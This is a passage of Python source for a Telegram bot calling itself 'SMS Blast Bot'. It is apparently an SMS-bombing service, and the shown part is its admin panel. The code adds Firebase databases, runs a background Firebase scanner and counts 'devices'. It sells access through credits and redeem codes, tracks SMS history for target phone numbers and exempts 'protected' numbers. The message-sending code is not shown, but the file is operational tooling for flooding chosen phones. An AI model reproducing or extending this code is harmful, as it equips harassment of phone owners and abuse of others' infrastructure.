                "label": url.replace("https://", "").replace("http://", "").split(".")[0],
                "added_at": int(time.time()),
            }
        )
        added += 1

    save(d)
    await state.clear()
    await msg.answer(
        f"{em(EMOJI_CHECK, '✅')} <b>{added} Firebase(s) Added Successfully!</b>\nTotal DBs: <b>{len(d.get('firebases', []))}</b>",
        reply_markup=kb_firebase_media(),
        parse_mode="HTML",
    )


@R.message(
    F.text.in_(
        {
            "📹 Manage Videos",
            "📹 ᴍᴀɴᴀɢᴇ ᴠɪᴅᴇᴏs",
            "📹 Videos",
            "📹 ᴠɪᴅᴇᴏs",
        }
    )
)
async def sub_manage_videos(msg: Message, state: FSMContext):
    d = load()
    uid = msg.from_user.id
    if is_admin(uid, d):
        await state.set_state(S.add_video)
        await msg.answer(
            f"{em(EMOJI_VIDEO, '📹')} <b>Video Manager ({len(d.get('videos', []))} Saved)</b>\n\n"
            f"Nayi video save karne ke liye **Video bhejiyega** ya File ID send karein.\n"
            f"<i>(Sabhi videos delete karne ke liye type karein: <code>DELETE ALL</code>)</i>",
            reply_markup=cancel_keyboard(),
            parse_mode="HTML",
        )
    else:
        videos = d.get("videos", [])
        if not videos:
            await msg.answer("❌ Abhi koi video available nahi hai!", parse_mode="HTML")
            return
        await msg.answer("📹 Sending video...")
        asyncio.create_task(
            send_random_video(
                msg.bot, msg.chat.id, caption=f"{em(EMOJI_VIDEO, '📹')} Enjoy your video!"
            )
        )


@R.message(S.add_video)
async def state_add_video_done(msg: Message, state: FSMContext):
    if msg.text in ["❌ Cancel", "❌ ᴄᴀɴᴄᴇʟ", "🔙 Back to Owner Panel"]:
        await btn_back_or_cancel(msg, state)
        return
    d = load()
    if not is_admin(msg.from_user.id, d):
        await state.clear()
        return

    if msg.text and msg.text.strip().upper() == "DELETE ALL":
        d["videos"] = []
        save(d)
        await state.clear()
        await msg.answer(
            "🗑 <b>Sabhi Videos Delete Ho Gayi Hain!</b>",
            reply_markup=kb_firebase_media(),
            parse_mode="HTML",
        )
        return

    video_file_id = None
    if msg.video:
        video_file_id = msg.video.file_id
    elif msg.document and msg.document.mime_type and msg.document.mime_type.startswith("video"):
        video_file_id = msg.document.file_id
    elif msg.text:
        video_file_id = msg.text.strip()

    if not video_file_id:
        await msg.answer(f"{em(EMOJI_CROSS, '❌')} Valid Video send karein:", parse_mode="HTML")
        return

    d.setdefault("videos", []).append(video_file_id)
    save(d)
    await state.clear()
    await msg.answer(
        f"{em(EMOJI_CHECK, '✅')} <b>Video Saved Successfully!</b>",
        reply_markup=kb_firebase_media(),
        parse_mode="HTML",
    )


@R.message(F.text.in_({"💰 Credits & Redeem", "💰 ᴄʀᴇᴅɪᴛs & ʀᴇᴅᴇᴇᴍ"}))
async def hub_credits_redeem(msg: Message):
    d = load()
    if not is_owner(msg.from_user.id, d):
        return
    await msg.answer(
        f"{em(EMOJI_MONEY, '💰')} <b>Credits & Redeem Code Hub</b>\n\nNiche diye gaye options select karein:",
        reply_markup=kb_credits_redeem(),
        parse_mode="HTML",
    )


@R.message(F.text.in_({"➕ Add Single User", "➕ ᴀᴅᴅ sɪɴɢʟᴇ ᴜsᴇʀ"}))
async def sub_add_single_user_cr(msg: Message, state: FSMContext):
    d = load()
    if not is_owner(msg.from_user.id, d):
        return
    await state.set_state(S.add_credits_uid)
    await msg.answer(
        "💰 User ID enter karein jisme credits add karna hai:",
        reply_markup=cancel_keyboard(),
        parse_mode="HTML",
    )


@R.message(S.add_credits_uid)
async def state_add_cr_uid(msg: Message, state: FSMContext):
    if msg.text in ["❌ Cancel", "❌ ᴄᴀɴᴄᴇʟ", "🔙 Back to Owner Panel"]:
        await btn_back_or_cancel(msg, state)
        return
    try:
        tuid = int(msg.text.strip())
    except Exception:
        await msg.answer("❌ Invalid User ID!")
        return
    await state.update_data(target_uid=tuid)
    await state.set_state(S.add_credits_amount)
    await msg.answer("Kitne credits add karne hain?")


@R.message(S.add_credits_amount)
async def state_add_cr_amt(msg: Message, state: FSMContext):
    if msg.text in ["❌ Cancel", "❌ ᴄᴀɴᴄᴇʟ", "🔙 Back to Owner Panel"]:
        await btn_back_or_cancel(msg, state)
        return
    try:
        amt = int(msg.text.strip())
    except Exception:
        await msg.answer("❌ Invalid Amount!")
        return
    data = await state.get_data()
    tuid = data["target_uid"]
    d = load()
    add_credits(tuid, amt, d, is_manual=True)
    save(d)
    await state.clear()
    await msg.answer(
        f"{em(EMOJI_CHECK, '✅')} Added {amt} credits to User <code>{tuid}</code>!",
        reply_markup=kb_credits_redeem(),
        parse_mode="HTML",
    )


@R.message(F.text.in_({"➖ Deduct Single User", "➖ ᴅᴇᴅᴜᴄᴛ sɪɴɢʟᴇ ᴜsᴇʀ"}))
async def sub_deduct_single_user_cr(msg: Message, state: FSMContext):
    d = load()
    if not is_owner(msg.from_user.id, d):
        return
    await state.set_state(S.deduct_credits_uid)
    await msg.answer(
        "💰 User ID enter karein jisme se credits deduct karna hai:",
        reply_markup=cancel_keyboard(),
        parse_mode="HTML",
    )


@R.message(S.deduct_credits_uid)
async def state_deduct_cr_uid(msg: Message, state: FSMContext):
    if msg.text in ["❌ Cancel", "❌ ᴄᴀɴᴄᴇʟ", "🔙 Back to Owner Panel"]:
        await btn_back_or_cancel(msg, state)
        return
    try:
        tuid = int(msg.text.strip())
    except Exception:
        await msg.answer("❌ Invalid User ID!")
        return
    await state.update_data(target_uid=tuid)
    await state.set_state(S.deduct_credits_amount)
    await msg.answer("Kitne credits deduct karne hain?")


@R.message(S.deduct_credits_amount)
async def state_deduct_cr_amt(msg: Message, state: FSMContext):
    if msg.text in ["❌ Cancel", "❌ ᴄᴀɴᴄᴇʟ", "🔙 Back to Owner Panel"]:
        await btn_back_or_cancel(msg, state)
        return
    try:
        amt = int(msg.text.strip())
    except Exception:
        await msg.answer("❌ Invalid Amount!")
        return
    data = await state.get_data()
    tuid = data["target_uid"]
    d = load()
    deduct_credits(tuid, amt, d)
    save(d)
    await state.clear()
    await msg.answer(
        f"{em(EMOJI_CHECK, '✅')} Deducted {amt} credits from User <code>{tuid}</code>!",
        reply_markup=kb_credits_redeem(),
        parse_mode="HTML",
    )


@R.message(F.text.in_({"💰 Add All Users", "💰 ᴀᴅᴅ ᴀʟʟ ᴜsᴇʀs"}))
async def sub_add_all_cr(msg: Message, state: FSMContext):
    d = load()
    if not is_owner(msg.from_user.id, d):
        return
    await state.set_state(S.add_all_credits_amount)
    await msg.answer(
        "💰 SABHI users ko kitne credits add karna hai?",
        reply_markup=cancel_keyboard(),
        parse_mode="HTML",
    )


@R.message(S.add_all_credits_amount)
async def state_add_all_cr_done(msg: Message, state: FSMContext):
    if msg.text in ["❌ Cancel", "❌ ᴄᴀɴᴄᴇʟ", "🔙 Back to Owner Panel"]:
        await btn_back_or_cancel(msg, state)
        return
    try:
        amt = int(msg.text.strip())
    except Exception:
        await msg.answer("❌ Invalid Amount!")
        return
    d = load()
    for uid_str in d.get("users", {}):
        d["users"][uid_str]["credits"] = d["users"][uid_str].get("credits", 0) + amt
    save(d)
    await state.clear()
    await msg.answer(
        f"{em(EMOJI_CHECK, '✅')} Sabhi users ko +{amt} credits add ho gaye!",
        reply_markup=kb_credits_redeem(),
        parse_mode="HTML",
    )


@R.message(F.text.in_({"💰 Deduct All Users", "💰 ᴅᴇᴅᴜᴄᴛ ᴀʟʟ ᴜsᴇʀs"}))
async def sub_deduct_all_cr(msg: Message, state: FSMContext):
    d = load()
    if not is_owner(msg.from_user.id, d):
        return
    await state.set_state(S.deduct_all_credits_amount)
    await msg.answer(
        "💰 SABHI users se kitne credits deduct karna hai?",
        reply_markup=cancel_keyboard(),
        parse_mode="HTML",
    )


@R.message(S.deduct_all_credits_amount)
async def state_deduct_all_cr_done(msg: Message, state: FSMContext):
    if msg.text in ["❌ Cancel", "❌ ᴄᴀɴᴄᴇʟ", "🔙 Back to Owner Panel"]:
        await btn_back_or_cancel(msg, state)
        return
    try:
        amt = int(msg.text.strip())
    except Exception:
        await msg.answer("❌ Invalid Amount!")
        return
    d = load()
    for uid_str in d.get("users", {}):
        curr = d["users"][uid_str].get("credits", 0)
        d["users"][uid_str]["credits"] = max(0, curr - amt)
    save(d)
    await state.clear()
    await msg.answer(
        f"{em(EMOJI_CHECK, '✅')} Sabhi users se {amt} credits deduct ho gaye!",
        reply_markup=kb_credits_redeem(),
        parse_mode="HTML",
    )


@R.message(F.text.in_({"🎁 Generate Redeem Code", "🎁 ɢᴇɴᴇʀᴀᴛᴇ ʀᴇᴅᴇᴇᴍ ᴄᴏᴅᴇ"}))
async def sub_redeem_codes_gen(msg: Message, state: FSMContext):
    d = load()
    if not is_owner(msg.from_user.id, d):
        return
    await state.set_state(S.gen_redeem_credits)
    await msg.answer(
        "🎁 Is redeem code mein kitne **CREDITS** dene hain? (Number type karein):",
        reply_markup=cancel_keyboard(),
        parse_mode="HTML",
    )


@R.message(S.gen_redeem_credits)
async def state_gen_credits(msg: Message, state: FSMContext):
    if msg.text in ["❌ Cancel", "❌ ᴄᴀɴᴄᴇʟ", "🔙 Back to Owner Panel"]:
        await btn_back_or_cancel(msg, state)
        return
    try:
        amt = int(msg.text.strip())
    except Exception:
        await msg.answer("❌ Sahi number enter karein:")
        return
    await state.update_data(redeem_credits=amt)
    await state.set_state(S.gen_redeem_uses)
    await msg.answer(
        "Ye code kitne **USERS** use kar sakte hain? (Number type karein):", parse_mode="HTML"
    )


@R.message(S.gen_redeem_uses)
async def state_gen_uses(msg: Message, state: FSMContext):
    if msg.text in ["❌ Cancel", "❌ ᴄᴀɴᴄᴇʟ", "🔙 Back to Owner Panel"]:
        await btn_back_or_cancel(msg, state)
        return
    try:
        uses = int(msg.text.strip())
    except Exception:
        await msg.answer("❌ Sahi number enter karein:")
        return
    data = await state.get_data()
    amt = data["redeem_credits"]
    code = "GIFT-" + "".join(random.choices(string.ascii_uppercase + string.digits, k=8))
    d = load()
    d.setdefault("redeem_codes", {})[code] = {
        "credits": amt,
        "uses_left": uses,
        "used_by": [],
    }
    save(d)
    await state.clear()
    await msg.answer(
        f"{em(EMOJI_GIFT, '🎁')} <b>Redeem Code Created!</b>\n\nCode: <code>{code}</code>\nCredits: <b>{amt}</b>\nUses: <b>{uses}</b>",
        reply_markup=kb_credits_redeem(),
        parse_mode="HTML",
    )


@R.message(F.text.in_({"📢 Broadcast & Stats", "📢 ʙʀᴏᴀᴅᴄᴀsᴛ & sᴛᴀᴛs"}))
async def hub_broadcast_stats(msg: Message):
    d = load()
    if not is_admin(msg.from_user.id, d):
        return
    await msg.answer(
        f"{em(EMOJI_BELL, '📢')} <b>Broadcast & Analytics Hub</b>\n\nNiche diye gaye options select karein:",
        reply_markup=kb_broadcast_stats(),
        parse_mode="HTML",
    )


@R.message(F.text.in_({"📢 Send Broadcast", "📢 sᴇɴᴅ ʙʀᴏᴀᴅᴄᴀsᴛ"}))
async def sub_broadcast_start(msg: Message, state: FSMContext):
    d = load()
    if not is_admin(msg.from_user.id, d):
        return
    await state.set_state(S.broadcast)
    await msg.answer(
        f"{em(EMOJI_BELL, '📢')} <b>Broadcast Announcement:</b>\n\nJo message sabhi users ko bhejna hai type karein:",
        reply_markup=cancel_keyboard(),
        parse_mode="HTML",
    )


@R.message(S.broadcast)
async def state_broadcast_done(msg: Message, state: FSMContext):
    if msg.text in ["❌ Cancel", "❌ ᴄᴀɴᴄᴇʟ", "🔙 Back to Owner Panel"]:
        await btn_back_or_cancel(msg, state)
        return
    d = load()
    users = list(d.get("users", {}).keys())
    success = 0
    await msg.answer(f"{em(EMOJI_WARNING, '⏳')} Broadcasting to {len(users)} users...")
    for uid_str in users:
        try:
            await msg.bot.send_message(
                int(uid_str), f"📢 <b>Announcement:</b>\n\n{html.escape(msg.text)}", parse_mode="HTML"
            )
            success += 1
            await asyncio.sleep(0.05)
        except Exception:
            pass
    await state.clear()
    await msg.answer(
        f"{em(EMOJI_CHECK, '✅')} Broadcast Done! Sent to <b>{success}/{len(users)}</b> users.",
        reply_markup=kb_broadcast_stats(),
        parse_mode="HTML",
    )


@R.message(F.text.in_({"🔗 Force Join Hub", "🔗 ғᴏʀᴄᴇ jᴏɪɴ ʜᴜʙ"}))
async def hub_force_join(msg: Message):
    d = load()
    if not is_owner(msg.from_user.id, d):
        return
    fj = d.get("force_join", {})
    fj_channels = fj.get("channels", [])
    ch_text = (
        "\n".join([f"• {c.get('title')} ({c.get('link')})" for c in fj_channels])
        or "<i>No channels configured</i>"
    )
    await msg.answer(
        f"{em(EMOJI_BELL, '🔗')} <b>Force Join Status:</b> {'🟢 ENABLED' if fj.get('enabled') else '🔴 DISABLED'}\n\n"
        f"<b>Configured Channels:</b>\n{ch_text}\n\n"
        f"Niche button se channel add/manage karein:",
        reply_markup=kb_force_join(),
        parse_mode="HTML",
    )


@R.message(F.text.in_({"➕ Add Channel Link", "➕ ᴀᴅᴅ ᴄʜᴀɴɴᴇʟ ʟɪɴᴋ"}))
async def sub_fj_add_link_start(msg: Message, state: FSMContext):
    d = load()
    if not is_owner(msg.from_user.id, d):
        return
    await state.set_state(S.fj_add_link)
    await msg.answer(
        f"{em(EMOJI_BELL, '🔗')} <b>Add Force Join Channel:</b>\n\n"
        f"Channel ka link ya @username send karein (e.g. <code>https://t.me/rebel_vps_feedback</code>):",
        reply_markup=cancel_keyboard(),
        parse_mode="HTML",
    )


@R.message(S.fj_add_link)
async def state_fj_add_link_done(msg: Message, state: FSMContext):
    if msg.text in ["❌ Cancel", "❌ ᴄᴀɴᴄᴇʟ", "🔙 Back to Owner Panel"]:
        await btn_back_or_cancel(msg, state)
        return
    d = load()
    raw_input = msg.text.strip()
    if raw_input.startswith("https://t.me/"):
        channel_user = "@" + raw_input.replace("https://t.me/", "").split("/")[0].strip()
        channel_url = raw_input
    elif raw_input.startswith("@"):
        channel_user = raw_input
        channel_url = f"https://t.me/{raw_input.lstrip('@')}"
    else:
        channel_user = "@" + raw_input
        channel_url = f"https://t.me/{raw_input}"

    try:
        chat = await msg.bot.get_chat(channel_user)
        channel_id = str(chat.id)
        channel_title = chat.title or "Official Channel"
        d.setdefault("force_join", {}).setdefault("channels", []).append(
            {
                "id": channel_id,
                "title": channel_title,
                "link": channel_url,
                "required": True,
            }
        )
        d["force_join"]["enabled"] = True
        save(d)
        await state.clear()
        await msg.answer(
            f"{em(EMOJI_CHECK, '✅')} <b>Channel Added:</b> {channel_title} (<code>{channel_id}</code>)",
            reply_markup=kb_force_join(),
            parse_mode="HTML",
        )
    except Exception as e:
        await msg.answer(
            f"❌ Error fetching channel: {e}\nEnsure karein bot channel me admin hai!",
            parse_mode="HTML",
        )


@R.message(F.text.in_({"🔄 Toggle Force Join", "🔄 ᴛᴏɢɢʟᴇ ғᴏʀᴄᴇ ᴊᴏɪɴ"}))
async def sub_fj_toggle(msg: Message):
    d = load()
    if not is_owner(msg.from_user.id, d):
        return
    d.setdefault("force_join", {})["enabled"] = not d.get("force_join", {}).get(
        "enabled", False
    )
    save(d)
    await msg.answer(
        f"Force Join Status: {'🟢 ENABLED' if d['force_join']['enabled'] else '🔴 DISABLED'}",
        reply_markup=kb_force_join(),
        parse_mode="HTML",
    )


@R.message(F.text.in_({"🗑 Clear All Channels", "🗑 ᴄʟᴇᴀʀ ᴀʟʟ ᴄʜᴀɴɴᴇʟs"}))
async def sub_fj_clear(msg: Message):
    d = load()
    if not is_owner(msg.from_user.id, d):
        return
    d.setdefault("force_join", {})["channels"] = []
    d["force_join"]["enabled"] = False
    save(d)
    await msg.answer(
        "🗑 <b>Force Join list cleared!</b>", reply_markup=kb_force_join(), parse_mode="HTML"
    )


@R.message(F.text.in_({"🔒 Security Shield", "🔒 sᴇᴄᴜʀɪᴛʏ sʜɪᴇʟᴅ"}))
async def hub_security_shield(msg: Message):
    d = load()
    if not is_owner(msg.from_user.id, d):
        return
    await msg.answer(
        f"{em(EMOJI_LOCK, '🔒')} <b>Security Shield & Protection Hub</b>\n\nNiche diye gaye options select karein:",
        reply_markup=kb_security_shield(),
        parse_mode="HTML",
    )


@R.message(F.text.in_({"🔒 Protect Number", "🔒 ᴘʀᴏᴛᴇᴄᴛ ɴᴜᴍʙᴇʀ"}))
async def sub_protect_number_start(msg: Message, state: FSMContext):
    d = load()
    if not is_owner(msg.from_user.id, d):
        return
    await state.set_state(S.protect_number)
    await msg.answer(
        f"{em(EMOJI_LOCK, '🔒')} Jis number ko protect karna hai send karein (10-digit ya +91):",
        reply_markup=cancel_keyboard(),
        parse_mode="HTML",
    )


@R.message(S.protect_number)
async def state_protect_number_done(msg: Message, state: FSMContext):
    if msg.text in ["❌ Cancel", "❌ ᴄᴀɴᴄᴇʟ", "🔙 Back to Owner Panel"]:
        await btn_back_or_cancel(msg, state)
        return
    num = normalize_number(msg.text)
    if not num:
        await msg.answer("❌ Invalid number format! Sahi number bhejo:")
        return
    global PROTECTED_NUMBERS
    PROTECTED_NUMBERS[num] = msg.from_user.id
    d = load()
    save(d)
    await state.clear()
    await msg.answer(
        f"{em(EMOJI_CHECK, '✅')} Number <code>{num}</code> is now PROTECTED!",
        reply_markup=kb_security_shield(),
        parse_mode="HTML",
    )


@R.message(F.text.in_({"🔓 Unprotect Number", "🔓 ᴜɴᴘʀᴏᴛᴇᴄᴛ ɴᴜᴍʙᴇʀ"}))
async def sub_unprotect_number_start(msg: Message, state: FSMContext):
    d = load()
    if not is_owner(msg.from_user.id, d):
        return
    await state.set_state(S.unprotect_number)
    await msg.answer(
        "🔓 Jis number ko UNPROTECT karna hai send karein (10-digit ya +91):",
        reply_markup=cancel_keyboard(),
        parse_mode="HTML",
    )


@R.message(S.unprotect_number)
async def state_unprotect_number_done(msg: Message, state: FSMContext):
    if msg.text in ["❌ Cancel", "❌ ᴄᴀɴᴄᴇʟ", "🔙 Back to Owner Panel"]:
        await btn_back_or_cancel(msg, state)
        return
    num = normalize_number(msg.text)
    global PROTECTED_NUMBERS
    if num in PROTECTED_NUMBERS:
        del PROTECTED_NUMBERS[num]
        d = load()
        save(d)
        await state.clear()
        await msg.answer(
            f"✅ Number <code>{num}</code> Unprotected!",
            reply_markup=kb_security_shield(),
            parse_mode="HTML",
        )
    else:
        await msg.answer(
            "❌ Ye number protected list me nahi hai!",
            reply_markup=kb_security_shield(),
            parse_mode="HTML",
        )
        await state.clear()


@R.message(F.text.in_({"🔐 View Protected List", "🔐 ᴠɪᴇᴡ ᴘʀᴏᴛᴇᴄᴛᴇᴅ ʟɪsᴛ"}))
async def sub_view_protected_list(msg: Message):
    d = load()
    if not is_owner(msg.from_user.id, d):
        return
    global PROTECTED_NUMBERS
    if not PROTECTED_NUMBERS:
        await msg.answer(
            f"{em(EMOJI_LOCK, '🔐')} <b>Protected Numbers:</b> 0",
            reply_markup=kb_security_shield(),
            parse_mode="HTML",
        )
        return
    plist = "\n".join([f"• <code>{n}</code>" for n in PROTECTED_NUMBERS])
    await msg.answer(
        f"{em(EMOJI_LOCK, '🔐')} <b>Protected Numbers ({len(PROTECTED_NUMBERS)}):</b>\n{plist}",
        reply_markup=kb_security_shield(),
        parse_mode="HTML",
    )


@R.message(F.text.in_({"📊 Track Number History", "📊 ᴛʀᴀᴄᴋ ɴᴜᴍʙᴇʀ ʜɪsᴛᴏʀʏ"}))
async def sub_track_number_start(msg: Message, state: FSMContext):
    d = load()
    if not is_owner(msg.from_user.id, d):
        return
    await state.set_state(S.track_number)
    await msg.answer(
        f"{em(EMOJI_STAR, '📊')} Jis number ka track history dekhna hai enter karein:",
        reply_markup=cancel_keyboard(),
        parse_mode="HTML",
    )


@R.message(S.track_number)
async def state_track_number_done(msg: Message, state: FSMContext):
    if msg.text in ["❌ Cancel", "❌ ᴄᴀɴᴄᴇʟ", "🔙 Back to Owner Panel"]:
        await btn_back_or_cancel(msg, state)
        return
    num = normalize_number(msg.text)
    if not num:
        await msg.answer("❌ Invalid number format!")
        return
    d = load()
    found = []
    for uid_str, hlist in d.get("sms_history", {}).items():
        if isinstance(hlist, list):
            for item in hlist:
                if isinstance(item, dict) and item.get("number") == num:
                    found.append((uid_str, item))
    await state.clear()
    if not found:
        await msg.answer(
            f"❌ Number <code>{num}</code> ke liye koi history nahi mili.",
            reply_markup=kb_security_shield(),
            parse_mode="HTML",
        )
        return
    lines = [f"📊 <b>Tracking History for {num} ({len(found)} records):</b>\n"]
    for uid_str, itm in found[-10:]:
        lines.append(
            f"• User: <code>{uid_str}</code> | {fmt_time(itm.get('timestamp',0))} | Status: {itm.get('status')}"
        )
    await msg.answer(
        "\n".join(lines), reply_markup=kb_security_shield(), parse_mode="HTML"
    )


@R.message(F.text.in_({"⚙️ System Settings", "⚙️ sʏsᴛᴇᴍ sᴇᴛᴛɪɴɢs"}))
async def hub_system_settings(msg: Message):
    d = load()
    if not is_owner(msg.from_user.id, d):
        await msg.answer("🚫 Access Denied!")
        return
    await msg.answer(
        f"{em(EMOJI_GEAR, '⚙️')} <b>Settings & Tools Menu</b>\n\nNiche diye gaye options me se select karein:",
        reply_markup=kb_system_settings(),
        parse_mode="HTML",
    )


@R.message(F.text.in_({"🔄 Toggle Free Mode", "🔄 ᴛᴏɢɢʟᴇ ғʀᴇᴇ ᴍᴏᴅᴇ"}))
async def sub_toggle_free_mode(msg: Message):
    d = load()
    if not is_owner(msg.from_user.id, d):
        return
    d["free_mode"] = not d.get("free_mode", False)
    save(d)
    await msg.answer(
        f"Free Mode is now: {'🟢 ENABLED' if d['free_mode'] else '🔴 DISABLED'}",
        reply_markup=kb_system_settings(),
        parse_mode="HTML",
    )


@R.message(F.text.in_({"🎁 Set Refer Bonus", "🎁 sᴇᴛ ʀᴇғᴇʀ ʙᴏɴᴜs"}))
async def sub_set_refer_bonus_start(msg: Message, state: FSMContext):
    d = load()
    if not is_owner(msg.from_user.id, d):
        return
    await state.set_state(S.set_ref_credits)
    await msg.answer(
        f"Current Refer Bonus: <b>{d.get('settings',{}).get('ref_credits',3)}</b>\n\nNaya bonus set karne ke liye number send karein:",
        reply_markup=cancel_keyboard(),
        parse_mode="HTML",
    )


@R.message(S.set_ref_credits)
async def state_set_refer_bonus_done(msg: Message, state: FSMContext):
    if msg.text in ["❌ Cancel", "❌ ᴄᴀɴᴄᴇʟ", "🔙 Back to Owner Panel"]:
        await btn_back_or_cancel(msg, state)
        return
    try:
        val = int(msg.text.strip())
    except Exception:
        await msg.answer("❌ Sahi number bhejo:")
        return
    d = load()
    d.setdefault("settings", {})["ref_credits"] = val
    save(d)
    await state.clear()
    await msg.answer(
        f"{em(EMOJI_CHECK, '✅')} Refer Credits set to <b>{val}</b>!",
        reply_markup=kb_system_settings(),
        parse_mode="HTML",
    )


@R.message(F.text.in_({"📋 SMS DB Overview", "📋 sᴍs ᴅʙ ᴏᴠᴇʀᴠɪᴇᴡ"}))
async def sub_sms_db_overview(msg: Message):
    d = load()
    if not is_owner(msg.from_user.id, d):
        return
    hist = d.get("sms_history", {})
    total_entries = sum(len(v) for v in hist.values() if isinstance(v, list))
    await msg.answer(
        f"{em(EMOJI_STAR, '📋')} <b>Total SMS Logged in DB:</b> <b>{total_entries}</b>",
        reply_markup=kb_system_settings(),
        parse_mode="HTML",
    )


@R.message(F.text.in_({"📤 Export Script", "📤 ᴇxᴘᴏʀᴛ sᴄʀɪᴘᴛ"}))
async def sub_export_script(msg: Message):
    if not is_owner(msg.from_user.id, load()):
        return
    if os.path.exists("bom.py"):
        await msg.answer_document(
            FSInputFile("bom.py"),
            caption="📦 <b>SMS Blast Bot Script Export</b>",
            reply_markup=kb_system_settings(),
            parse_mode="HTML",
        )
    else:
        await msg.answer(
            "Script file not found!",
            reply_markup=kb_system_settings(),
            parse_mode="HTML",
        )


@R.message(F.text.in_({"📜 Export Full Logs", "📜 ᴇxᴘᴏʀᴛ ғᴜʟʟ ʟᴏɢs"}))
async def sub_export_full_logs(msg: Message, state: FSMContext):
    await cmd_logs(msg, state)


# ========== FALLBACK HANDLERS ==========
@R.callback_query()
async def fallback_callback(cq: CallbackQuery):
    await cq.answer()


@R.message()
async def fallback_message(msg: Message):
    log.info(f"Unhandled Message from {msg.from_user.id}: {msg.text}")


# ========== MAIN ENTRYPOINT ==========
async def main():
    bot = Bot(token=BOT_TOKEN)
    dp = Dispatcher(storage=MemoryStorage())
    dp.include_router(R)

    try:
        await bot.delete_webhook(drop_pending_updates=True)
    except Exception as e:
        log.warning(f"Webhook flush note: {e}")

    me = await bot.get_me()
    log.info(f"@{me.username} — SMS Blast Bot {_VERSION} initialized successfully!")

    scanner_task = asyncio.create_task(background_firebase_scanner(bot))
    backup_task = asyncio.create_task(background_backup_sender(bot))

    async def notify_owner_async():
        try:
            d = load()
            total_fbs = len(d.get("firebases", []))
            devices = get_cached_devices()
            await bot.send_message(
                MAIN_OWNER,
                f"{em(EMOJI_ROCKET, '🚀')} <b>SMS Blast Bot {_VERSION} Online!</b>\n@{me.username}\n"
                f"<code>{datetime.now().strftime('%Y-%m-%d %H:%M:%S')}</code>\n\n"
                f"{em(EMOJI_GEAR, '🔄')} <b>Background Scanner:</b> Active\n"
                f"📦 <b>Auto Database Backup:</b> Every 1 Hour -> Log Channel\n"
                f"{em(EMOJI_WARNING, '⏱')} Auto-Scan Interval: <b>1 minute</b>\n"
                f"{em(EMOJI_STAR, '👥')} <b>Per-User Sessions:</b> ENABLED\n"
                f"{em(EMOJI_ROCKET, '🚀')} <b>Concurrent Users:</b> 1000+\n"
                f"{em(EMOJI_LOCK, '🔒')} <b>Number Protection:</b> ENABLED\n"
                f"{em(EMOJI_VIDEO, '📹')} <b>Video Section & Auto-Send:</b> ENABLED\n"
                f"{em(EMOJI_MONEY, '💸')} <b>Credit Transfer:</b> ENABLED\n"
                f"👤 <b>Bot Owner:</b> {SUPER_ADMIN_NAME}\n"
                f"🔥 <b>Loaded Databases:</b> {total_fbs}\n"
                f"📱 <b>Total Devices:</b> {len(devices)}",
                parse_mode="HTML",
            )
        except Exception as e:
            log.warning(f"Owner notify note: {e}")

    asyncio.create_task(notify_owner_async())

    try:
        await dp.start_polling(bot, allowed_updates=dp.resolve_used_update_types())
    finally:
        log.info("Shutting down background tasks gracefully...")
        scanner_task.cancel()
        backup_task.cancel()
        await asyncio.gather(scanner_task, backup_task, return_exceptions=True)
        await bot.session.close()
        log.info("Bot successfully stopped.")


if __name__ == "__main__":
    try:
        asyncio.run(main())
    except (KeyboardInterrupt, SystemExit):
        log.info("Bot stopped cleanly by user. Safe exit!")
